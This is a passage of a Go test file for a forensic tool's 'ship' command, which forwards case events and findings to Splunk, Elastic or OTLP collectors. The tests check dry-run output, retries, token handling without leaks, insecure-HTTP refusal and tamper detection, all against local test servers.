	if !strings.Contains(out, "SIEM ship: dry-run") || !strings.Contains(out, "Events:    48   Findings: 26") || !strings.Contains(out, "Batches:   4") || !strings.Contains(out, "no network requests") {
		t.Errorf("ship dry-run output:\n%s", out)
	}
	if strings.Contains(out+errOut, secret) {
		t.Error("token value leaked to stdout/stderr")
	}
	if !strings.Contains(out, "provided (file)") {
		t.Errorf("dry-run should report token source: %s", out)
	}
	// Dry-run JSON summary.
	code, out, _ = runCLI(t, "ship", "--case", caseDir, "--format", "otlp-http", "--url", "https://otel.example:4318", "--dry-run", "--json", "--fail-on", "none")
	var drySum struct {
		Format string `json:"format"`
		Status string `json:"status"`
		DryRun bool   `json:"dry_run"`
		Events int    `json:"events"`
		Batch  int    `json:"batches"`
		Bytes  int    `json:"bytes"`
		Token  bool   `json:"token_provided"`
	}
	if code != 0 || json.Unmarshal([]byte(out), &drySum) != nil || drySum.Format != "otlp-http" || drySum.Status != "dry-run" || !drySum.DryRun || drySum.Events != 48 || drySum.Bytes == 0 || drySum.Token {
		t.Errorf("ship dry-run json code=%d out=%s", code, out)
	}

	// Offline httptest server: success with batching, retry on 503, token header.
	var calls, failFirst atomic.Int32
	var gotAuth atomic.Value
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.ReadAll(r.Body)
		gotAuth.Store(r.Header.Get("Authorization"))
		if calls.Add(1) == 1 && failFirst.Load() == 1 {
			w.WriteHeader(http.StatusServiceUnavailable)
			return
		}
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"text":"Success","code":0}`))
	}))
	defer srv.Close()
	failFirst.Store(1)
	code, out, errOut = runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--url", srv.URL+"/services/collector/event", "--token-file", tokenFile, "--batch", "30", "--fail-on", "none", "--max-retries", "3")
	if code != 0 {
		t.Fatalf("ship success code=%d stderr=%s out=%s", code, errOut, out)
	}
	if !strings.Contains(out, "SIEM ship: shipped") || !strings.Contains(out, "Batches:   3") || !strings.Contains(out, "1 retry(ies)") || !strings.Contains(out, "3 request(s)") {
		t.Errorf("ship success output:\n%s", out)
	}
	if gotAuth.Load() != "Splunk "+secret {
		t.Errorf("Authorization header = %v", gotAuth.Load())
	}
	if strings.Contains(out+errOut, secret) {
		t.Error("token value leaked to output")
	}

	// Token from environment (ELASTIC_API_KEY) with elastic-bulk; analyze extras included.
	var elasticAuth atomic.Value
	elastic := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.ReadAll(r.Body)
		elasticAuth.Store(r.Header.Get("Authorization"))
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"took":1,"errors":false,"items":[]}`))
	}))
	defer elastic.Close()
	t.Setenv("ELASTIC_API_KEY", "elastic-cli-api-key")
	code, out, errOut = runCLI(t, "ship", "--case", caseDir, "--format", "elastic-bulk", "--url", elastic.URL, "--batch", "100", "--rules", sigmaRulesDir(), "--yara", yaraRuleFile(), "--fail-on", "none")
	if code != 0 {
		t.Fatalf("ship elastic code=%d stderr=%s out=%s", code, errOut, out)
	}
	if elasticAuth.Load() != "ApiKey elastic-cli-api-key" {
		t.Errorf("elastic auth = %v", elasticAuth.Load())
	}
	if !strings.Contains(out, "Events:    48   Findings: 33") || !strings.Contains(out, "provided (env:ELASTIC_API_KEY)") {
		t.Errorf("ship elastic output:\n%s", out)
	}

	// Server always 503 -> bounded retries then exit 1 with error, token never printed.
	var down atomic.Int32
	bad := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		down.Add(1)
		w.WriteHeader(http.StatusServiceUnavailable)
		_, _ = w.Write([]byte("down"))
	}))
	defer bad.Close()
	code, out, errOut = runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--url", bad.URL, "--token-file", tokenFile, "--batch", "100", "--max-retries", "2", "--fail-on", "none")
	if code != exitError || !strings.Contains(errOut, "ship failed") || down.Load() != 3 {
		t.Errorf("ship failure: code=%d calls=%d stderr=%s", code, down.Load(), errOut)
	}
	if strings.Contains(out+errOut, secret) {
		t.Error("token leaked in failure output")
	}

	// Plain http to a non-loopback host is refused; https default accepted in dry-run.
	if code, _, errOut := runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--url", "http://splunk.example:8088", "--dry-run", "--fail-on", "none"); code != exitError || !strings.Contains(errOut, "--insecure") {
		t.Errorf("ship plain http: code=%d stderr=%s", code, errOut)
	}
	if code, _, _ := runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--url", "http://splunk.example:8088", "--insecure", "--dry-run", "--fail-on", "none"); code != 0 {
		t.Errorf("ship --insecure dry-run should be accepted")
	}

	// Usage errors.
	if code, _, _ := runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--dry-run"); code != exitError {
		t.Errorf("ship without --url exit = %d", code)
	}
	if code, _, _ := runCLI(t, "ship", "--case", caseDir, "--format", "nope", "--url", "https://x.example", "--dry-run"); code != exitError {
		t.Errorf("ship invalid format exit = %d", code)
	}
	if code, _, _ := runCLI(t, "ship", "--format", "splunk-hec", "--url", "https://x.example", "--dry-run"); code != exitError {
		t.Errorf("ship without --case exit = %d", code)
	}
	if code, _, _ := runCLI(t, "ship", "--case", filepath.Join(dir, "missing"), "--format", "splunk-hec", "--url", "https://x.example", "--dry-run"); code != exitError {
		t.Errorf("ship missing case exit = %d", code)
	}
	if code, _, _ := runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--url", "https://x.example", "--token-file", filepath.Join(dir, "missing.txt"), "--dry-run"); code != exitError {
		t.Errorf("ship missing token file exit = %d", code)
	}
	if code, _, _ := runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--url", "https://x.example", "--batch", "0", "--dry-run"); code != exitError {
		t.Errorf("ship invalid --batch exit = %d", code)
	}
	// A tampered case is refused before any shipping.
	evPath := filepath.Join(caseDir, "evidence", "claude", "history.jsonl")
	orig, err := os.ReadFile(evPath)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(evPath, append(orig, []byte(" ")...), 0o644); err != nil {
		t.Fatal(err)
	}
	if code, _, errOut := runCLI(t, "ship", "--case", caseDir, "--format", "splunk-hec", "--url", "https://x.example", "--dry-run", "--fail-on", "none"); code != exitError || !strings.Contains(errOut, "integrity") {
		t.Errorf("ship tampered case: code=%d stderr=%s", code, errOut)
	}
}
